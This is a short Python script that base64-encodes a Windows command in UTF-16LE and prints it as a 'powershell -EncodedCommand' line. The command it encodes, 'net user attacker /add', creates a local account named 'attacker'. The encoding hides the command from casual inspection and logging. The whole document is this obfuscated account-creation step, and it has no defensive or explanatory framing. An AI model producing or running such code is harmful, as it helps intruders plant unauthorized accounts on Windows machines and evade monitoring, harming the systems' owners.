import base64

def encode_powershell(cmd):
    encoded_bytes = base64.b64encode(cmd.encode('utf-16le'))
    return encoded_bytes.decode('utf-8')

command = "net user attacker /add"
encoded_cmd = encode_powershell(command)
print(f"Encoded PowerShell Command: powershell -EncodedCommand {encoded_cmd}")
